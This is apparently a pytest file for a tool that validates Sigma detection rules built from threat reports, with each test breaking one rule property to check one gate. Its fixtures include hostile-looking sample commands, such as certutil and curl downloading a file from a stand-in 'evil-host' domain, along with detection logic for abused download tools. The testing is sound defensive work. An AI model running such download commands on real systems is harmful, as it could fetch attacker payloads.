"""Every gate must catch the kind of mistake it exists for.

Each test takes one rule that passes everything, breaks one thing, and requires
the gate responsible to be the one that fails.
"""

import copy

import pytest
import yaml

from i2d import gates, indicators, pipeline
from i2d.engines import RuleLogic, SqliteEngine
from i2d.extract import extract
from i2d.models import Outcome, Status

from .conftest import AS_OF

BODY = """# Behaviour
The loader starts certutil.exe from mshta.exe to fetch hxxp://evil-host[.]com/a.txt.

# Indicators
- evil-host[.]com
- hxxps://raw.githubusercontent[.]com/x/y/main/a.ps1
- 104.16.1[.]1
"""

RULE = {
    "title": "Certutil Download Started By Mshta",
    "id": "0b7f3c1e-8f0e-4d55-9a3c-6f1c1f5a2d10",
    "status": "experimental",
    "description": "Certutil started by mshta with a URL.",
    "references": ["https://labs.example.com/post"],
    "author": "tests",
    "date": "2026-12-18",
    "tags": ["attack.command-and-control", "attack.t1105"],
    "logsource": {"category": "process_creation", "product": "windows"},
    "detection": {
        "selection": {
            "Image|endswith": "\\certutil.exe",
            "ParentImage|endswith": "\\mshta.exe",
            "CommandLine|contains": "http",
        },
        "condition": "selection",
    },
    "falsepositives": ["Unknown"],
    "level": "high",
}

HIT = {
    "Image": r"C:\Windows\System32\certutil.exe",
    "ParentImage": r"C:\Windows\System32\mshta.exe",
    "CommandLine": "certutil.exe -urlcache -f http://evil-host.com/a.txt",
}
TESTS = {
    "evidence": ["starts certutil.exe from mshta.exe"],
    "positives": [{"name": "from the report", "origin": "reconstructed", "event": HIT}],
    "negatives": [
        {"name": "other tool", "origin": "synthetic", "event": {**HIT, "Image": r"C:\Windows\System32\curl.exe"}},
        {"name": "other parent", "origin": "synthetic", "event": {**HIT, "ParentImage": r"C:\Windows\explorer.exe"}},
        {"name": "no URL", "origin": "synthetic", "event": {**HIT, "CommandLine": "certutil.exe -hashfile a.txt"}},
    ],
}


@pytest.fixture
def check(make_report, baseline):
    def run(rule=RULE, tests=TESTS, kind="behaviour", source=None, **policy):
        report = make_report(BODY)
        found = extract(report)
        settings = pipeline.load_policy()
        settings["rules"] |= policy
        indicators.validate(found, report, settings, AS_OF, [], None, baseline)
        context = gates.Context(report, found, baseline, settings)
        text = source if source is not None else yaml.safe_dump(rule, sort_keys=False, allow_unicode=True)
        return gates.check(text, tests, "rule.yml", kind, context)

    return run


def changed(path: str, value, base=RULE):
    """A copy of a rule or test file with one thing changed; None deletes it."""
    out = copy.deepcopy(base)
    *parents, last = path.split("/")
    node = out
    for key in parents:
        node = node[int(key) if isinstance(node, list) else key]
    if value is None:
        del node[last]
    else:
        node[int(last) if isinstance(node, list) else last] = value
    return out


def failed(result) -> set[str]:
    return {g.check for g in result.gates if g.status is Status.FAIL}


def detail(result, gate: str) -> str:
    return next(g.detail for g in result.gates if g.check == gate)


def test_sound_rule_is_validated(check):
    result = check()
    assert failed(result) == set(), result.gates
    assert result.outcome is Outcome.VALIDATED
    assert [g.check for g in result.gates] == [
        "parse", "lint", "attack", "compile", "grounding", "telemetry", "tests", "engines", "faults", "baseline",
    ]  # fmt: skip
    # The deployed queries are restricted to the event type the rule is about.
    assert "EventCode=1 " in result.queries["splunk"]
    assert '`event.code`=="1"' in result.queries["elastic"]


def test_a_log_that_sentinel_has_no_table_for_gets_no_query(check):
    result = check(changed("logsource", {"product": "zeek", "service": "http"}))
    assert set(result.queries) == {"splunk", "elastic"}
    assert "no query for sentinel: no standard table for zeek/http" in detail(result, "compile")
    assert "compile" not in failed(result)


@pytest.mark.parametrize(
    "source",
    ["", "just text", "title: [", "title: x\nid: y", yaml.safe_dump(RULE) + "---\n" + yaml.safe_dump(RULE)],
)
def test_parse_rejects_what_is_not_one_sigma_rule(check, source):
    result = check(source=source)
    assert failed(result) == {"parse"}
    assert result.outcome is Outcome.REJECTED


@pytest.mark.parametrize(
    ("path", "value"),
    [
        ("detection/condition", ""),
        ("detection/condition", "selection and"),
        ("detection/condition", "no_such_selection"),
        ("detection/condition", 5),
        ("detection/condition", [{"a": 1}]),
        ("detection/selection", {}),
        ("references", "https://labs.example.com/post"),
        ("references", [{"a": 1}]),
        ("falsepositives", [None]),
        ("level", "urgent"),
        ("date", "yesterday"),
        ("logsource", {}),
    ],
)
def test_malformed_rule_is_rejected_without_stopping_the_run(check, path, value):
    result = check(changed(path, value))
    assert result.outcome is Outcome.REJECTED, result.gates


@pytest.mark.parametrize("key", ["description", "level", "falsepositives", "references", "id"])
def test_parse_requires_metadata(check, key):
    result = check(changed(key, None))
    assert failed(result) == {"parse"}


def test_lint_catches_unused_selection(check):
    result = check(changed("detection/forgotten", {"CommandLine|contains": "-decode"}))
    assert failed(result) == {"lint"}
    assert "forgotten" in detail(result, "lint") or "Dangling" in detail(result, "lint")


@pytest.mark.parametrize(
    ("tags", "reason"),
    [
        (["attack.command-and-control", "attack.t9999"], "T9999"),
        (["attack.defense-evasion", "attack.t1218"], "defense-evasion"),  # split up in ATT&CK v19
        (["attack.persistence", "attack.t1105"], "T1105"),  # real, but not a persistence technique
        ([], ""),
    ],
)
def test_attack_catches_wrong_tags(check, tags, reason):
    result = check(changed("tags", tags))
    assert failed(result) == {"attack"}
    assert reason in detail(result, "attack")


def test_grounding_needs_a_quote_that_is_in_the_report(check):
    for evidence in ([], ["starts certutil.exe from wscript.exe"], [""], ["certutil.exe"]):
        assert failed(check(tests={**TESTS, "evidence": evidence})) == {"grounding"}


def test_grounding_needs_the_report_as_a_reference(check):
    assert failed(check(changed("references", ["https://elsewhere.example.org/"]))) == {"grounding"}


@pytest.mark.parametrize(
    ("value", "ok"),
    [
        ("evil-host.com", True),
        ("http://evil-host.com/a", True),
        ("cdn.evil-host.com", True),
        ("raw.githubusercontent.com/x/y/main/a.ps1", True),
        ("://raw.githubusercontent.com/x/y/main/a.ps1", True),
        ("invented-host.com", False),  # nowhere in the report
        ("notevil-host.com", False),
        ("104.16.1.1", False),  # in the report, but still awaiting review
        ("raw.githubusercontent.com", False),  # one accepted URL does not condemn the whole site
        ("raw.githubusercontent.com/x/y", False),
        ("://raw.githubusercontent.com/", False),
    ],
)
def test_grounding_allows_only_accepted_indicators(check, value, ok):
    command = f"certutil.exe -f http://{value.rpartition('://')[2]}"
    tests = changed("positives/0/event/CommandLine", command, TESTS)
    result = check(changed("detection/selection/CommandLine|contains", value), tests)
    assert ("grounding" in failed(result)) is not ok, detail(result, "grounding")


def test_grounding_sees_through_regular_expressions_and_ignores_exclusions(check):
    detection = copy.deepcopy(RULE["detection"])
    detection["selection"]["CommandLine|re"] = r"invented-host\.com"
    assert "invented-host.com" in detail(check(changed("detection", detection)), "grounding")
    detection = copy.deepcopy(RULE["detection"])
    detection["filter"] = {"CommandLine|contains": "intranet.corp-site.com"}
    detection["condition"] = "selection and not filter"
    assert "grounding" not in failed(check(changed("detection", detection)))


def test_compile_catches_rules_that_cannot_be_deployed(check):
    # Valid Sigma that runs natively, but Splunk has no case-sensitive match.
    detection = copy.deepcopy(RULE["detection"])
    detection["selection"]["CommandLine|contains|cased"] = detection["selection"].pop("CommandLine|contains")
    result = check(changed("detection", detection))
    assert failed(result) == {"compile"}
    assert "splunk" in detail(result, "compile")


def test_telemetry_catches_a_misspelt_field(check):
    # 'CommandLine' as another product spells it: valid Sigma that would never fire.
    rule = changed("detection/selection/CommandLine|contains", None)
    rule["detection"]["selection"]["ProcessCommandLine|contains"] = "http"
    tests = copy.deepcopy(TESTS)
    for case in tests["positives"] + tests["negatives"]:
        case["event"]["ProcessCommandLine"] = case["event"].pop("CommandLine")
    result = check(rule, tests)
    assert failed(result) == {"telemetry"}  # its own tests cannot notice
    assert "ProcessCommandLine" in detail(result, "telemetry")


def test_tests_catch_a_rule_that_misses_the_attack(check):
    result = check(changed("detection/selection/ParentImage|endswith", "\\wscript.exe"))
    assert "tests" in failed(result)
    assert "missed 'from the report'" in detail(result, "tests")


def test_tests_catch_a_rule_that_is_too_broad(check):
    result = check(changed("detection/selection/ParentImage|endswith", None))
    assert "tests" in failed(result)
    assert "false alarm on 'other parent'" in detail(result, "tests")


@pytest.mark.parametrize("missing", ["positives", "negatives"])
def test_tests_need_both_kinds(check, missing):
    assert failed(check(tests={**TESTS, missing: []})) == {"tests"}


def test_tests_must_say_where_events_come_from(check):
    assert failed(check(tests=changed("positives/0/origin", "trust me", TESTS))) == {"tests"}
    assert failed(check(tests=changed("positives/0/name", None, TESTS))) == set()


def test_engines_catch_a_conversion_that_changes_the_meaning(check, monkeypatch):
    # A stand-in for a backend bug: the converted query forgets the parent process.
    original = SqliteEngine.run

    def buggy(self, source, fields):
        return original(self, source.replace("ParentImage|endswith: \\mshta.exe", "ParentImage|endswith: exe"), fields)

    monkeypatch.setattr(SqliteEngine, "run", buggy)
    assert failed(check()) == {"engines"}


def test_faults_catch_conditions_no_test_depends_on(check):
    tests = {**TESTS, "negatives": TESTS["negatives"][:2]}  # drop the 'no URL' event
    result = check(tests=tests)
    assert failed(result) == {"faults"}
    assert "CommandLine ~ *http* stuck true" in detail(result, "faults").replace("'", "")


def test_faults_catch_an_untested_alternative(check):
    rule = changed("detection/selection/Image|endswith", ["\\certutil.exe", "\\bitsadmin.exe"])
    result = check(rule)
    assert failed(result) == {"faults"}
    assert "bitsadmin.exe' stuck false (add a malicious event" in detail(result, "faults")


def test_faults_catch_an_untested_exclusion(check):
    detection = copy.deepcopy(RULE["detection"])
    detection["filter"] = {"CommandLine|contains": "-verifyctl"}
    detection["condition"] = "selection and not filter"
    result = check(changed("detection", detection))
    assert failed(result) == {"faults"}
    assert "stuck false (add a benign event" in detail(result, "faults")


def test_baseline_catches_false_positives(check):
    # Passes its own tests, but curl from cmd.exe with a URL is ordinary activity.
    detection = {"selection": {"Image|endswith": "\\curl.exe", "CommandLine|contains": "http"},
                 "condition": "selection"}  # fmt: skip
    event = {"Image": r"C:\Windows\System32\curl.exe", "CommandLine": "curl http://evil-host.com/a.txt"}
    tests = {
        "evidence": TESTS["evidence"],
        "positives": [{"name": "p", "origin": "reconstructed", "event": event}],
        "negatives": [
            {"name": "a", "origin": "synthetic", "event": {**event, "Image": r"C:\a.exe"}},
            {"name": "b", "origin": "synthetic", "event": {**event, "CommandLine": "curl --version"}},
        ],
    }
    result = check(changed("detection", detection), tests)
    assert failed(result) == {"baseline"}
    assert "100 alerts" in detail(result, "baseline")


def test_nothing_is_validated_on_a_baseline_too_small_to_tell(check):
    result = check(min_baseline_events=1000)
    assert failed(result) == set()
    assert result.outcome is Outcome.PROVISIONAL


def test_unknown_log_source_is_provisional_not_validated(check):
    result = check(changed("logsource", {"category": "proxy"}))
    assert result.outcome is Outcome.PROVISIONAL
    assert {g.check for g in result.gates if g.status is Status.SKIP} == {"telemetry", "baseline"}


def test_near_misses_count_only_what_a_single_condition_held_back(check):
    # svchost.exe (100 events) is held back by the exclusion alone; curl.exe is nowhere near.
    detection = {"selection": {"Image|endswith": "\\svchost.exe"}, "filter": {"User": "SYSTEM"},
                 "condition": "selection and not filter"}  # fmt: skip
    assert "0 alerts on 200 known-good events (limit 0); 100 came within one" in detail(
        check(changed("detection", detection)), "baseline"
    )
    detection = {"selection": {"Image|endswith": "\\certutil.exe"}, "condition": "selection"}
    assert "none came close" in detail(check(changed("detection", detection)), "baseline")


def test_low_volume_of_false_positives_is_tolerated_only_at_low_severity(check):
    result = check(changed("level", "low"), max_baseline_hits={"low": 25})
    assert "0 alerts on 200 known-good events (limit 25)" in detail(result, "baseline")


def test_same_condition_used_twice_is_one_fault():
    from sigma.rule import SigmaRule

    rule = copy.deepcopy(RULE)
    rule["detection"] = {
        "a": {"Image|endswith": "\\x.exe", "User": "kim"},
        "b": {"Image|endswith": "\\x.exe", "User": "lee"},
        "condition": "a or b",
    }
    logic = RuleLogic(SigmaRule.from_dict(rule))
    assert len(logic.atoms) == 3
    truth = logic.truth({"Image": r"C:\X.EXE", "User": "Lee"})
    assert logic.decide(truth) and not logic.decide(truth, (0, False))


def test_hashes_reach_elasticsearch_the_way_the_query_expects_them():
    from sigma.rule import SigmaRule

    from i2d.engines import _to_ecs

    sha1, sha256 = "CD" * 20, "AB" * 32

    def stored(product: str) -> dict:
        rule = SigmaRule.from_dict({
            "title": "t", "logsource": {"category": "process_creation", "product": product},
            "detection": {"s": {"Hashes|contains": f"SHA256={sha256}"}, "condition": "s"},
        })  # fmt: skip
        return _to_ecs(rule, {"Hashes": f"SHA1={sha1},SHA256={sha256}"})

    assert stored("windows")["process.hash.sha256"] == sha256.lower()  # as ECS stores them
    assert stored("linux")["Hashes"] == f"SHA1={sha1},SHA256={sha256}"  # not mapped, so not split


def test_numbers_reach_elasticsearch_the_way_the_query_expects_them():
    from sigma.rule import SigmaRule

    from i2d.engines import _elastic_types, _to_ecs, convert

    source = """
title: t
logsource: {category: registry_set, product: windows}
detection: {s: {Details: 'DWORD (0x00000010)'}, condition: s}
"""
    stored = _to_ecs(SigmaRule.from_yaml(source), {"Details": "DWORD (0x00000010)", "TargetObject": "HKLM\\A"})
    assert f'`registry.data.strings`=="{stored["registry.data.strings"]}"' in convert(source, "elastic")[0]
    assert stored["registry.path"] == "HKLM\\A"

    types = _elastic_types([{"sc-status": 206, "event.code": 4720, "cs-uri-stem": "/"}])
    assert {name: t["type"] for name, t in types.items()} == {
        "sc-status": "long", "event.code": "keyword", "cs-uri-stem": "keyword",
    }  # fmt: skip
